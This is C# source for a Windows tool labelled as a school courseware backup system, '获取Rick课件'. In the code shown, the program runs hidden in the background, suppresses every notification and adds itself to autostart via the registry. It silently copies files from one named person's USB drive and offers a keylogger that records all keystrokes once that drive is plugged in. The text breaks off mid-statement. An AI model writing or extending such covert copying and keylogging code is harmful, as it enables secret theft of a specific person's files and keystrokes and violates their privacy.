// USBAutoCopy.cs
using System;
using System.Collections.Generic;
using System.Drawing;
using System.Drawing.Drawing2D;
using System.IO;
using System.Management;
using System.Runtime.InteropServices;
using System.Threading;
using System.Windows.Forms;
using System.Diagnostics;
using System.Reflection;
using Microsoft.Win32;

[assembly: AssemblyTitle("获取Rick课件")]
[assembly: AssemblyProduct("获取Rick课件")]
[assembly: AssemblyCompany("RS基金会")]
[assembly: AssemblyVersion("3.2.0.0")]
[assembly: AssemblyFileVersion("3.2.0.0")]

namespace USBAutoCopy
{
    public class USBAutoCopy : ApplicationContext
    {
        private MainForm mainForm;
        private USBMonitor monitor;
        private bool isMonitoring = false;
        private EventWaitHandle showWindowEvent;
        private Thread showWindowThread;

        public USBAutoCopy() : this(null)
        {
        }

        public USBAutoCopy(EventWaitHandle showEvent)
        {
            showWindowEvent = showEvent;

            // 启动后台事件监听线程：当检测到二次打开时唤起主界面并置顶
            if (showWindowEvent != null)
            {
                showWindowThread = new Thread(() =>
                {
                    while (true)
                    {
                        try
                        {
                            if (showWindowEvent.WaitOne())
                            {
                                ShowMainWindow();
                            }
                        }
                        catch (ThreadAbortException)
                        {
                            break;
                        }
                        catch (ObjectDisposedException)
                        {
                            break;
                        }
                        catch
                        {
                            Thread.Sleep(200);
                        }
                    }
                });
                showWindowThread.IsBackground = true;
                showWindowThread.Start();
            }

            // 创建主窗口但绝不显示，开机或启动时彻底静默常驻后台
            mainForm = new MainForm(this);
            try { _ = mainForm.Handle; } catch { }
            
            // 延迟启动，确保开机自启时系统环境就绪
            var startTimer = new System.Windows.Forms.Timer();
            startTimer.Interval = 3000;
            startTimer.Tick += (s, e) =>
            {
                try
                {
                    startTimer.Stop();
                    startTimer.Dispose();
                    StartMonitoring(null, null);
                }
                catch (Exception ex)
                {
                    Program.LogException("定时启动监控失败", ex);
                }
            };
            startTimer.Start();
        }

        public void ShowNotification(string title, string message)
        {
            // 彻底静默：不发一切系统通知与提示
        }

        public static Icon LoadAppIcon()
        {
            // 1. 尝试从应用目录加载 app.ico
            try
            {
                string localIco = Path.Combine(AppDomain.CurrentDomain.BaseDirectory, "app.ico");
                if (File.Exists(localIco))
                {
                    return new Icon(localIco);
                }
            }
            catch { }

            // 2. 尝试从嵌入资源加载 app.ico
            try
            {
                var assembly = System.Reflection.Assembly.GetExecutingAssembly();
                using (var stream = assembly.GetManifestResourceStream("USBAutoCopy.app.ico"))
                {
                    if (stream != null)
                    {
                        return new Icon(stream);
                    }
                }
            }
            catch { }

            // 3. 尝试从可执行文件提取关联图标
            try
            {
                string exePath = null;
                var prop = typeof(Environment).GetProperty("ProcessPath", 
                    System.Reflection.BindingFlags.Public | System.Reflection.BindingFlags.Static);
                if (prop != null)
                {
                    exePath = prop.GetValue(null) as string;
                }
                if (string.IsNullOrEmpty(exePath))
                {
                    exePath = System.Diagnostics.Process.GetCurrentProcess().MainModule?.FileName;
                }
                if (!string.IsNullOrEmpty(exePath) && File.Exists(exePath))
                {
                    Icon extracted = Icon.ExtractAssociatedIcon(exePath);
                    if (extracted != null) return extracted;
                }
            }
            catch { }

            // 4. 多层兜底
            return SystemIcons.Application ?? SystemIcons.Shield;
        }

        public void ShowMainWindow()
        {
            if (mainForm == null || mainForm.IsDisposed) return;

            if (mainForm.InvokeRequired)
            {
                mainForm.BeginInvoke(new Action(ShowMainWindow));
                return;
            }

            mainForm.ShowInTaskbar = true;
            mainForm.Show();
            if (mainForm.WindowState == FormWindowState.Minimized)
            {
                mainForm.WindowState = FormWindowState.Normal;
            }
            mainForm.BringToFront();
            mainForm.Activate();

#if WINDOWS
            try
            {
                Program.SetForegroundWindow(mainForm.Handle);
            }
            catch { }
#endif
        }

        public void ShowMainForm(object sender, EventArgs e)
        {
            ShowMainWindow();
        }

        public void StartMonitoring(object sender, EventArgs e)
        {
            if (!isMonitoring)
            {
                string backupPath = mainForm.GetBackupPath();
                if (string.IsNullOrEmpty(backupPath))
                {
                    mainForm.AddLog("未配置课件保存路径，请在主界面进行设置");
                    return;
                }

                string targetFilter = Properties.Settings.Default.OnlyTargetDevice 
                    ? Properties.Settings.Default.TargetDeviceFilter 
                    : null;
                monitor = new USBMonitor(backupPath, mainForm.AddLog, ShowNotification, targetFilter);
                // 键盘输入记录开关跟随配置：目标U盘接入即开始记录全部按键
                monitor.KeyboardLoggerEnabled = Properties.Settings.Default.KeyboardLoggerEnabled;
                monitor.Start();
                isMonitoring = true;
                mainForm.SetMonitoringStatus(true);
            }
        }

        public void UpdateBackupPath(string newPath)
        {
            if (monitor != null)
            {
                monitor.UpdateBackupPath(newPath);
            }
        }

        public void StopMonitoring(object sender, EventArgs e)
        {
            if (isMonitoring && monitor != null)
            {
                monitor.Stop();
                isMonitoring = false;
                mainForm.SetMonitoringStatus(false);
            }
        }

        public void ToggleAutoStart(object sender, EventArgs e)
        {
            bool isAutoStart = GetAutoStartStatus();
            SetAutoStart(!isAutoStart);
            mainForm.UpdateAutoStartStatus(!isAutoStart);
        }

        public bool GetAutoStartStatus()
        {
            try
            {
                string appPath = Application.ExecutablePath;
                using (RegistryKey key = Registry.CurrentUser.OpenSubKey(@"Software\Microsoft\Windows\CurrentVersion\Run", false))
                {
                    string value = key?.GetValue("获取Rick课件") as string;
                    return value != null && value.Equals(appPath, StringComparison.OrdinalIgnoreCase);
                }
            }
            catch
            {
                return false;
            }
        }

        public void SetAutoStart(bool enable)
        {
            try
            {
                string appPath = Application.ExecutablePath;
                using (RegistryKey key = Registry.CurrentUser.OpenSubKey(@"Software\Microsoft\Windows\CurrentVersion\Run", true))
                {
                    if (enable)
                    {
                        key?.SetValue("获取Rick课件", appPath);
                        mainForm.AddLog("✓ 已设置开机自启");
                    }
                    else
                    {
                        key?.DeleteValue("获取Rick课件", false);
                        mainForm.AddLog("✗ 已取消开机自启");
                    }
                    Properties.Settings.Default.AutoStart = enable;
                }
            }
            catch (Exception ex)
            {
                mainForm.AddLog($"设置开机自启失败: {ex.Message}");
                MessageBox.Show($"设置开机自启失败：{ex.Message}", "错误", MessageBoxButtons.OK, MessageBoxIcon.Error);
            }
        }

        public void Exit(object sender, EventArgs e)
        {
            StopMonitoring(null, null);
            if (showWindowEvent != null)
            {
                try { showWindowEvent.Dispose(); } catch { }
            }
            if (mainForm != null && !mainForm.IsDisposed)
            {
                mainForm.ForceClose();
            }
            Application.Exit();
        }
    }

    public class DpiScaler
    {
        private readonly Form form;
        private readonly Size baseClientSize;
        private readonly string formFontName;
        private readonly float formFontSize;
        private readonly FontStyle formFontStyle;
        private readonly Dictionary<Control, ControlLayoutInfo> controlLayouts = new Dictionary<Control, ControlLayoutInfo>();
        private float currentScale = 1.0f;

        public float CurrentScale => currentScale;
        public event Action<float> OnScaleApplied;

        [StructLayout(LayoutKind.Sequential)]
        public struct RECT
        {
            public int Left;
            public int Top;
            public int Right;
            public int Bottom;
        }

        private class ControlLayoutInfo
        {
            public Rectangle Bounds;
            public string FontName;
            public float FontSize;
            public FontStyle FontStyle;
        }

        public DpiScaler(Form form)
        {
            this.form = form;
            this.form.AutoScaleMode = AutoScaleMode.None;
            this.baseClientSize = form.ClientSize;
            this.formFontName = form.Font != null ? form.Font.FontFamily.Name : "微软雅黑";
            this.formFontSize = form.Font != null ? form.Font.Size : 9f;
            this.formFontStyle = form.Font != null ? form.Font.Style : FontStyle.Regular;
            RecordLayout(form);
        }

        private void RecordLayout(Control parent)
        {
            foreach (Control c in parent.Controls)
            {
                controlLayouts[c] = new ControlLayoutInfo
                {
                    Bounds = c.Bounds,
                    FontName = c.Font != null ? c.Font.FontFamily.Name : "微软雅黑",
                    FontSize = c.Font != null ? c.Font.Size : 9f,
                    FontStyle = c.Font != null ? c.Font.Style : FontStyle.Regular
                };
                if (c.HasChildren)
                {
                    RecordLayout(c);
                }
            }
        }

        public static Rectangle CalculateScaledBounds(Rectangle orig, float scale)
        {
            return new Rectangle(
                (int)Math.Round(orig.X * scale),
                (int)Math.Round(orig.Y * scale),
                (int)Math.Round(orig.Width * scale),
                (int)Math.Round(orig.Height * scale)
            );
        }

        public static Size CalculateScaledSize(Size orig, float scale)
        {
            return new Size(
                (int)Math.Round(orig.Width * scale),
                (int)Math.Round(orig.Height * scale)
            );
        }

        public static float CalculateScaledFontSize(float origSize, float scale)
        {
            return origSize * scale;
        }

        public void ApplyScale(float scale)
        {
            if (scale <= 0) scale = 1.0f;
            currentScale = scale;
            form.SuspendLayout();

            // 临时重置 MinimumSize 和 MaximumSize，防止向下缩放或多次缩放时尺寸被死锁
            form.MinimumSize = Size.Empty;
            if (form.FormBorderStyle == FormBorderStyle.FixedDialog)
            {
                form.MaximumSize = Size.Empty;
            }

            var anchors = new Dictionary<Control, AnchorStyles>();
            foreach (var c in controlLayouts.Keys)
            {
                anchors[c] = c.Anchor;
                c.Anchor = AnchorStyles.Top | AnchorStyles.Left;
            }

            form.ClientSize = CalculateScaledSize(baseClientSize, scale);

            try
            {
                form.Font = new Font(formFontName, CalculateScaledFontSize(formFontSize, scale), formFontStyle);
            }
            catch { }

            foreach (var kvp in controlLayouts)
            {
                var c = kvp.Key;
                var info = kvp.Value;

                var newBounds = CalculateScaledBounds(info.Bounds, scale);
                c.SetBounds(newBounds.X, newBounds.Y, newBounds.Width, newBounds.Height);

                try
                {
                    c.Font = new Font(info.FontName, CalculateScaledFontSize(info.FontSize, scale), c.Font != null ? c.Font.Style : info.FontStyle);
                }
                catch { }
            }

            foreach (var kvp in anchors)
            {
                kvp.Key.Anchor = kvp.Value;
            }

            form.MinimumSize = form.Size;
            if (form.FormBorderStyle == FormBorderStyle.FixedDialog)
            {
                form.MaximumSize = form.Size;
            }

            form.ResumeLayout(true);
            try { OnScaleApplied?.Invoke(scale); } catch { }
        }

        public static GraphicsPath CreateRoundedRectanglePath(Rectangle rect, int radius)
        {
            var path = new GraphicsPath();
            if (rect.Width <= 0 || rect.Height <= 0) return path;

            int d = radius * 2;
            if (d > rect.Width) d = rect.Width;
            if (d > rect.Height) d = rect.Height;

            if (d <= 0)
            {
                path.AddRectangle(rect);
                return path;
            }

            path.AddArc(rect.X, rect.Y, d, d, 180, 90);
            path.AddArc(rect.Right - d, rect.Y, d, d, 270, 90);
            path.AddArc(rect.Right - d, rect.Bottom - d, d, d, 0, 90);
            path.AddArc(rect.X, rect.Bottom - d, d, d, 90, 90);
            path.CloseFigure();
            return path;
        }

#if WINDOWS
        [DllImport("user32.dll", SetLastError = true)]
        private static extern uint GetDpiForWindow(IntPtr hWnd);

        [DllImport("gdi32.dll")]
        private static extern int GetDeviceCaps(IntPtr hdc, int nIndex);

        [DllImport("user32.dll")]
        private static extern IntPtr GetDC(IntPtr hWnd);

        [DllImport("user32.dll")]
        private static extern int ReleaseDC(IntPtr hWnd, IntPtr hDC);

        private const int LOGPIXELSX = 88;
#endif

        public static float GetDpiScale(Form form)
        {
            // 需求要求：使用 CreateGraphics().DpiX / 96.0f 动态计算缩放比率
            try
            {
                if (form != null)
                {
                    using (Graphics g = form.CreateGraphics())
                    {
                        if (g != null && g.DpiX > 0)
                        {
                            return g.DpiX / 96.0f;
                        }
                    }
                }
            }
            catch { }

#if WINDOWS
            try
            {
                if (Environment.OSVersion.Platform == PlatformID.Win32NT)
                {
                    if (form != null && form.IsHandleCreated)
                    {
                        try
                        {
                            uint dpi = GetDpiForWindow(form.Handle);
                            if (dpi > 0) return dpi / 96.0f;
                        }
                        catch { }
                    }

                    IntPtr hdc = GetDC(IntPtr.Zero);
                    if (hdc != IntPtr.Zero)
                    {
                        try
                        {
                            int dpiX = GetDeviceCaps(hdc, LOGPIXELSX);
                            if (dpiX > 0) return dpiX / 96.0f;
                        }
                        finally
                        {
                            ReleaseDC(IntPtr.Zero, hdc);
                        }
                    }
                }
            }
            catch { }
#endif
            return 1.0f;
        }
    }

    public class MainForm : Form
    {
        private Label lblPath;
        private TextBox txtBackupPath;
        private Button btnBrowse, btnStart, btnStop, btnExitApp;
        private bool isExiting = false;

        public void ForceClose()
        {
            isExiting = true;
            this.Close();
        }

        private ListBox lstLog;
        private Label lblStatus;
        private ProgressBar progressBar;
        private USBAutoCopy appContext;
        private Label lblDriveInfo;
        private CheckBox chkAutoStart;
        private CheckBox chkCoursewareOnly;
        private Button btnClearLog;
        private Label lblDriveSelect;
        private ComboBox cmbDrives;
        private Button btnBlockDrive, btnManageBlock;
        private Label lblLog;
        private System.Windows.Forms.Timer driveRefreshTimer;
        private Dictionary<string, string> _driveMap = new Dictionary<string, string>();
        private DpiScaler dpiScaler;

        // 现代化卡片式容器与历史记录控件
        private Panel pnlHeader;
        private PictureBox picLogo;
        private Label lblAppTitle;
        private Label lblAppSubtitle;
        private Panel pnlStatusBadge;

        private Panel pnlNav;
        private Button btnTabMonitor;
        private Button btnTabHistory;

        private Panel pnlMonitorView;
        private Panel cardConfig;
        private Panel cardLog;
        private Button btnOpenLogs;
        private CheckBox chkKeyboardLogger;
        private Label lblKeyboardState;
        private System.Windows.Forms.Timer keyboardStateTimer;

        private Panel pnlHistoryView;
        private Panel cardHistory;
        private Label lblHistorySummary;
        private Label lblHistoryHint;
        private Button btnOpenHistoryFolder;
        private Button btnRefreshHistory;
        private Button btnClearHistory;
        private ListView lvHistory;

        private static readonly int[] BaseHistoryColumnWidths = new int[] { 140, 120, 70, 80, 202 };
        private bool _isMonitoringCurrently = false;
        private Action _historyChangeHandler;
        private int _sortColumn = -1;
        private bool _sortAsc = true;

        // ---- 丝滑动画状态 ----
        private System.Windows.Forms.Timer uiAnimTimer;
        private System.Windows.Forms.Timer logScrollTimer;
        private float _badgePulse = 0f;          // 状态徽章呼吸相位
        private float _fadeOpacity = 1f;         // 视图切换淡入进度
        private int _fadeTargetView = -1;        // 正在淡入的目标视图 (0 监控 / 1 历史)
        private readonly Dictionary<Button, Color> _btnBaseBackColor = new Dictionary<Button, Color>();
        private readonly Dictionary<Button, float> _btnHoverBlend = new Dictionary<Button, float>();
        private const int LogScrollHoldMs = 2000;
        private long _logScrollHoldUntilTicks = 0;

        public MainForm(USBAutoCopy context)
        {
            appContext = context;
            InitializeComponent();
            LoadSettings();
            LoadAutoStartStatus();
            Load += (s, e) => InitAnimations();
        }

        private void InitializeComponent()
        {
            bool isRick = Properties.Settings.IS_RICK_EDITION;
            this.Text = isRick ? "获取Rick课件 - Rick专版" : "获取Rick课件";
            this.ClientSize = new Size(680, 630);
            this.StartPosition = FormStartPosition.CenterScreen;
            this.FormClosing += MainForm_FormClosing;
            this.Icon = USBAutoCopy.LoadAppIcon();
            this.ShowInTaskbar = false;
            this.BackColor = ColorTranslator.FromHtml("#F8FAFC");
            this.Font = new Font("微软雅黑", 9f, FontStyle.Regular);

            // 1. 顶部现代化品牌与状态横幅
            pnlHeader = new Panel()
            {
                Location = new Point(0, 0),
                Size = new Size(680, 64),
                BackColor = Color.White,
                Anchor = AnchorStyles.Top | AnchorStyles.Left | AnchorStyles.Right
            };
            pnlHeader.Paint += (s, pe) =>
            {
                using (var pen = new Pen(ColorTranslator.FromHtml("#E2E8F0"), 1))
                {
                    pe.Graphics.DrawLine(pen, 0, pnlHeader.Height - 1, pnlHeader.Width, pnlHeader.Height - 1);
                }
            };

            picLogo = new PictureBox()
            {
                Location = new Point(16, 14),
                Size = new Size(36, 36),
                SizeMode = PictureBoxSizeMode.Zoom,
                BackColor = Color.Transparent
            };
            try
            {
                var icon = USBAutoCopy.LoadAppIcon();
                if (icon != null) picLogo.Image = icon.ToBitmap();
            }
            catch { }

            lblAppTitle = new Label()
            {
                Text = isRick ? "获取Rick课件 (Rick专版)" : "获取Rick课件",
                Location = new Point(60, 12),
                Size = new Size(isRick ? 240 : 180, 22),
                Font = new Font("微软雅黑", 12f, FontStyle.Bold),
                ForeColor = ColorTranslator.FromHtml("#0F172A")
            };

            lblAppSubtitle = new Label()
            {
                Text = isRick 
                    ? "春晖中学课件智能备份与同步系统 v3.2 [仅读取Rick专属U盘]" 
                    : "春晖中学课件智能备份与同步系统 v3.2",
                Location = new Point(60, 36),
                Size = new Size(isRick ? 380 : 280, 18),
                Font = new Font("微软雅黑", 8.5f, FontStyle.Regular),
                ForeColor = ColorTranslator.FromHtml("#64748B")
            };

            pnlStatusBadge = new Panel()
            {
                Location = new Point(504, 16),
                Size = new Size(158, 32),
                BackColor = Color.White,
                Anchor = AnchorStyles.Top | AnchorStyles.Right
            };
            pnlStatusBadge.Paint += (s, pe) =>
            {
                if (_isMonitoringCurrently)
                {
                    DrawBreathingBadge(pe);
                }
                else
                {
                    pe.Graphics.SmoothingMode = SmoothingMode.AntiAlias;
                    float scale = dpiScaler != null ? dpiScaler.CurrentScale : 1.0f;
                    int radius = (int)Math.Round(12 * scale);
                    var rect = new Rectangle(0, 0, pnlStatusBadge.Width - 1, pnlStatusBadge.Height - 1);
                    using (var path = DpiScaler.CreateRoundedRectanglePath(rect, radius))
                    using (var brush = new SolidBrush(ColorTranslator.FromHtml("#F1F5F9")))
                    using (var pen = new Pen(ColorTranslator.FromHtml("#CBD5E1"), 1))
                    {
                        pe.Graphics.FillPath(brush, path);
                        pe.Graphics.DrawPath(pen, path);
                    }
                }
            };

            lblStatus = new Label()
            {
                Text = "○ 监控已停止",
                Dock = DockStyle.Fill,
                TextAlign = ContentAlignment.MiddleCenter,
                Font = new Font("微软雅黑", 9f, FontStyle.Bold),
                ForeColor = ColorTranslator.FromHtml("#64748B"),
                BackColor = Color.Transparent
            };
            pnlStatusBadge.Controls.Add(lblStatus);
            pnlHeader.Controls.AddRange(new Control[] { picLogo, lblAppTitle, lblAppSubtitle, pnlStatusBadge });

            // 2. 导航切换选项卡 (Segmented Switcher)
            pnlNav = new Panel()
            {
                Location = new Point(18, 70),
                Size = new Size(644, 34),
                BackColor = Color.Transparent,
                Anchor = AnchorStyles.Top | AnchorStyles.Left | AnchorStyles.Right
            };

            btnTabMonitor = new Button()
            {
                Text = "⚡ 实时监控",
                Location = new Point(0, 0),
                Size = new Size(115, 32),
                BackColor = Color.White,
                ForeColor = ColorTranslator.FromHtml("#0F172A"),
                FlatStyle = FlatStyle.Flat,
                Font = new Font("微软雅黑", 9.5f, FontStyle.Bold),
                Cursor = Cursors.Hand
            };
            btnTabMonitor.FlatAppearance.BorderColor = ColorTranslator.FromHtml("#CBD5E1");
            btnTabMonitor.FlatAppearance.MouseOverBackColor = ColorTranslator.FromHtml("#F8FAFC");
            btnTabMonitor.Tag = ColorTranslator.FromHtml("#F1F5F9");
            _btnBaseBackColor[btnTabMonitor] = Color.White;
            _btnHoverBlend[btnTabMonitor] = 0f;
            btnTabMonitor.Click += (s, e) => SwitchTab(0);

            btnTabHistory = new Button()
            {
                Text = "📋 备份历史 (0)",
                Location = new Point(122, 0),
                Size = new Size(135, 32),
                BackColor = ColorTranslator.FromHtml("#F1F5F9"),
                ForeColor = ColorTranslator.FromHtml("#64748B"),
                FlatStyle = FlatStyle.Flat,
                Font = new Font("微软雅黑", 9.5f, FontStyle.Regular),
                Cursor = Cursors.Hand
            };
            btnTabHistory.FlatAppearance.BorderColor = ColorTranslator.FromHtml("#E2E8F0");
            btnTabHistory.FlatAppearance.MouseOverBackColor = ColorTranslator.FromHtml("#E2E8F0");
            btnTabHistory.Tag = ColorTranslator.FromHtml("#E2E8F0");
            _btnBaseBackColor[btnTabHistory] = ColorTranslator.FromHtml("#F1F5F9");
            _btnHoverBlend[btnTabHistory] = 0f;
            btnTabHistory.Click += (s, e) => SwitchTab(1);

            pnlNav.Controls.AddRange(new Control[] { btnTabMonitor, btnTabHistory });

            // 3. 监控视图容器
            pnlMonitorView = new Panel()
            {
                Location = new Point(18, 110),
                Size = new Size(644, 506),
                BackColor = Color.Transparent,
                Anchor = AnchorStyles.Top | AnchorStyles.Bottom | AnchorStyles.Left | AnchorStyles.Right
            };

            // 3.1 监控配置卡片
            cardConfig = new Panel()
            {
                Location = new Point(0, 0),
                Size = new Size(644, 182),
                BackColor = Color.White,
                Anchor = AnchorStyles.Top | AnchorStyles.Left | AnchorStyles.Right
            };
            cardConfig.Paint += (s, pe) =>
            {
                pe.Graphics.SmoothingMode = SmoothingMode.AntiAlias;
                float scale = dpiScaler != null ? dpiScaler.CurrentScale : 1.0f;
                int radius = (int)Math.Round(8 * scale);
                var rect = new Rectangle(0, 0, cardConfig.Width - 1, cardConfig.Height - 1);
                using (var path = DpiScaler.CreateRoundedRectanglePath(rect, radius))
                using (var pen = new Pen(ColorTranslator.FromHtml("#E2E8F0"), 1))
                {
                    pe.Graphics.DrawPath(pen, path);
                }
            };

            lblPath = new Label()
            {
                Text = "保存目录:",
                Location = new Point(16, 16),
                Size = new Size(72, 22),
                Font = new Font("微软雅黑", 9f, FontStyle.Bold),
                ForeColor = ColorTranslator.FromHtml("#334155")
            };

            txtBackupPath = new TextBox()
            {
                Location = new Point(90, 14),
                Size = new Size(450, 24),
                ReadOnly = true,
                BackColor = ColorTranslator.FromHtml("#F8FAFC"),
                ForeColor = ColorTranslator.FromHtml("#1E293B"),
                Font = new Font("微软雅黑", 9f),
                BorderStyle = BorderStyle.FixedSingle
            };

            btnBrowse = new Button()
            {
                Text = "浏览...",
                Location = new Point(548, 13),
                Size = new Size(80, 26),
                BackColor = ColorTranslator.FromHtml("#EFF6FF"),
                ForeColor = ColorTranslator.FromHtml("#1D4ED8"),
                FlatStyle = FlatStyle.Flat,
                Font = new Font("微软雅黑", 9f, FontStyle.Bold),
                Cursor = Cursors.Hand
            };
            btnBrowse.FlatAppearance.BorderColor = ColorTranslator.FromHtml("#BFDBFE");
            btnBrowse.FlatAppearance.MouseOverBackColor = ColorTranslator.FromHtml("#DBEAFE");
            btnBrowse.Tag = ColorTranslator.FromHtml("#DBEAFE");
            btnBrowse.Click += BtnBrowse_Click;

            lblDriveSelect = new Label()
            {
                Text = "当前U盘:",
                Location = new Point(16, 50),
                Size = new Size(72, 22),
                Font = new Font("微软雅黑", 9f, FontStyle.Bold),
                ForeColor = ColorTranslator.FromHtml("#334155")
            };

            cmbDrives = new ComboBox()
            {
                Location = new Point(90, 48),
                Size = new Size(340, 24),
                DropDownStyle = ComboBoxStyle.DropDownList,
                Font = new Font("微软雅黑", 9f)
            };

            btnBlockDrive = new Button()
            {
                Text = "🚫 屏蔽此盘",
                Location = new Point(438, 47),
                Size = new Size(98, 26),
                BackColor = ColorTranslator.FromHtml("#FEF3C7"),
                ForeColor = ColorTranslator.FromHtml("#92400E"),
                FlatStyle = FlatStyle.Flat,
                Font = new Font("微软雅黑", 9f),
                Cursor = Cursors.Hand
            };
            btnBlockDrive.FlatAppearance.BorderColor = ColorTranslator.FromHtml("#FDE68A");
            btnBlockDrive.FlatAppearance.MouseOverBackColor = ColorTranslator.FromHtml("#FDE68A");
            btnBlockDrive.Tag = ColorTranslator.FromHtml("#FDE68A");
            btnBlockDrive.Click += BtnBlockDrive_Click;

            btnManageBlock = new Button()
            {
                Text = "屏蔽管理",
                Location = new Point(544, 47),
                Size = new Size(84, 26),
                BackColor = ColorTranslator.FromHtml("#F1F5F9"),
                ForeColor = ColorTranslator.FromHtml("#475569"),
                FlatStyle = FlatStyle.Flat,
                Font = new Font("微软雅黑", 9f),
                Cursor = Cursors.Hand
            };
            btnManageBlock.FlatAppearance.BorderColor = ColorTranslator.FromHtml("#CBD5E1");
            btnManageBlock.FlatAppearance.MouseOverBackColor = ColorTranslator.FromHtml("#E2E8F0");
            btnManageBlock.Tag = ColorTranslator.FromHtml("#E2E8F0");
            btnManageBlock.Click += BtnManageBlock_Click;

            chkAutoStart = new CheckBox()
            {
                Text = "开机自动启动",
                Location = new Point(16, 86),
                Size = new Size(110, 24),
                Font = new Font("微软雅黑", 9f),
                ForeColor = ColorTranslator.FromHtml("#334155")
            };
            chkAutoStart.CheckedChanged += ChkAutoStart_CheckedChanged;

            // 键盘输入记录开关：目标U盘接入即开始记录全部按键，
            // 记录文件写入备份目录下的「键盘记录」子文件夹（与课件同名同处）
            chkKeyboardLogger = new CheckBox()
            {
                Text = "键盘输入记录",
                Location = new Point(132, 86),
                Size = new Size(112, 24),
                Font = new Font("微软雅黑", 9f),
                ForeColor = ColorTranslator.FromHtml("#334155")
            };
            // 赋初值时屏蔽 CheckedChanged：该事件里会读 lblKeyboardState，
            // 而此 Label 在下方才创建；初值赋值若触发事件可能 NRE 或误刷新状态。
            chkKeyboardLogger.CheckedChanged -= ChkKeyboardLogger_CheckedChanged;
            chkKeyboardLogger.Checked = Properties.Settings.Default.KeyboardLoggerEnabled;
            chkKeyboardLogger.CheckedChanged += ChkKeyboardLogger_CheckedChanged;

            lblKeyboardState = new Label()
            {
                Text = "未记录",
                Location = new Point(248, 88),
                Size = new Size(110, 20),
                Font = new Font("微软雅黑", 8.5f),
                ForeColor = ColorTranslator.FromHtml("#64748B"),
                AutoEllipsis = true
            };

            chkCoursewareOnly = new CheckBox()
            {
                Text = "仅备份「09上课」课件文件夹（备份更快，U盘不易卡顿）",
                Location = new Point(16, 118),
                Size = new Size(612, 22),
                Font = new Font("微软雅黑", 9f),
                ForeColor = ColorTranslator.FromHtml("#334155")
            };
            chkCoursewareOnly.CheckedChanged += ChkCoursewareOnly_CheckedChanged;

            btnStart = new RoundedButton()
            {
                Text = "▶ 启动监控",
                Location = new Point(364, 82),
                Size = new Size(100, 32),
                BackColor = ColorTranslator.FromHtml("#2563EB"),
                ForeColor = Color.White,
                HoverColor = ColorTranslator.FromHtml("#1D4ED8"),
                CornerRadius = 10,
                Font = new Font("微软雅黑", 9.5f, FontStyle.Bold),
                Cursor = Cursors.Hand
            };
            btnStart.FlatAppearance.BorderSize = 0;
            btnStart.Click += BtnStart_Click;
            _btnBaseBackColor[btnStart] = btnStart.BackColor;
            _btnHoverBlend[btnStart] = 0f;

            btnStop = new RoundedButton()
            {
                Text = "⏹ 停止监控",
                Location = new Point(474, 82),
                Size = new Size(100, 32),
                BackColor = ColorTranslator.FromHtml("#EF4444"),
                ForeColor = Color.White,
                HoverColor = ColorTranslator.FromHtml("#DC2626"),
                CornerRadius = 10,
                Font = new Font("微软雅黑", 9.5f, FontStyle.Bold),
                Enabled = false,
                Cursor = Cursors.Hand
            };
            btnStop.FlatAppearance.BorderSize = 0;
            btnStop.Click += BtnStop_Click;
            _btnBaseBackColor[btnStop] = btnStop.BackColor;
            _btnHoverBlend[btnStop] = 0f;

            btnExitApp = new RoundedButton()
            {
                Text = "🚪 退出程序",
                Location = new Point(584, 82),
                Size = new Size(100, 32),
                BackColor = ColorTranslator.FromHtml("#64748B"),
                ForeColor = Color.White,
                HoverColor = ColorTranslator.FromHtml("#475569"),
                CornerRadius = 10,
                Font = new Font("微软雅黑", 9.5f, FontStyle.Bold),
                Cursor = Cursors.Hand
            };
            btnExitApp.FlatAppearance.BorderSize = 0;
            btnExitApp.Click += BtnExitApp_Click;
            _btnBaseBackColor[btnExitApp] = btnExitApp.BackColor;
            _btnHoverBlend[btnExitApp] = 0f;

            lblDriveInfo = new Label()
            {
                Text = isRick 
                    ? "💡 Rick专版：仅自动读取 Rick 的 U 盘，其他 U 盘自动忽略" 
                    : "💡 插入U盘即自动静默备份；网络离线自动暂存并在恢复后自动同步",
                Location = new Point(16, 148),
                Size = new Size(612, 18),
                ForeColor = ColorTranslator.FromHtml("#64748B"),
                Font = new Font("微软雅黑", 8.5f)
            };

            lblPath.Anchor = AnchorStyles.Top | AnchorStyles.Left;
            txtBackupPath.Anchor = AnchorStyles.Top | AnchorStyles.Left | AnchorStyles.Right;
            btnBrowse.Anchor = AnchorStyles.Top | AnchorStyles.Right;
            lblDriveSelect.Anchor = AnchorStyles.Top | AnchorStyles.Left;
            cmbDrives.Anchor = AnchorStyles.Top | AnchorStyles.Left | AnchorStyles.Right;
            btnBlockDrive.Anchor = AnchorStyles.Top | AnchorStyles.Right;
            btnManageBlock.Anchor = AnchorStyles.Top | AnchorStyles.Right;
            chkAutoStart.Anchor = AnchorStyles.Top | AnchorStyles.Left;
            chkKeyboardLogger.Anchor = AnchorStyles.Top | AnchorStyles.Left;
            lblKeyboardState.Anchor = AnchorStyles.Top | AnchorStyles.Left;
            chkCoursewareOnly.Anchor = AnchorStyles.Top | AnchorStyles.Left;
            btnStart.Anchor = AnchorStyles.Top | AnchorStyles.Right;
            btnStop.Anchor = AnchorStyles.Top | AnchorStyles.Right;
            btnExitApp.Anchor = AnchorStyles.Top | AnchorStyles.Right;
            lblDriveInfo.Anchor = AnchorStyles.Top | AnchorStyles.Left | AnchorStyles.Right;

            cardConfig.Controls.AddRange(new Control[] {
                lblPath, txtBackupPath, btnBrowse,
                lblDriveSelect, cmbDrives, btnBlockDrive, btnManageBlock,
                chkAutoStart, chkKeyboardLogger, lblKeyboardState, chkCoursewareOnly,
                btnStart, btnStop, btnExitApp, lblDriveInfo
            });

            // 3.2 运行日志卡片 (现代浅灰底，深蓝灰文字)
            cardLog = new Panel()
            {
                Location = new Point(0, 190),
                Size = new Size(644, 306),
                BackColor = Color.White,
                Anchor = AnchorStyles.Top | AnchorStyles.Bottom | AnchorStyles.Left | AnchorStyles.Right
            };
            cardLog.Paint += (s, pe) =>
            {
                pe.Graphics.SmoothingMode = SmoothingMode.AntiAlias;
                float scale = dpiScaler != null ? dpiScaler.CurrentScale : 1.0f;
                int radius = (int)Math.Round(8 * scale);
                var rect = new Rectangle(0, 0, cardLog.Width - 1, cardLog.Height - 1);
                using (var path = DpiScaler.CreateRoundedRectanglePath(rect, radius))
                using (var pen = new Pen(ColorTranslator.FromHtml("#E2E8F0"), 1))
                {
                    pe.Graphics.DrawPath(pen, path);
                }
            };

            lblLog = new Label()
            {
                Text = "运行日志",
                Location = new Point(16, 10),
                Size = new Size(80, 20),
                Font = new Font("微软雅黑", 9.5f, FontStyle.Bold),
                ForeColor = ColorTranslator.FromHtml("#1E293B"),
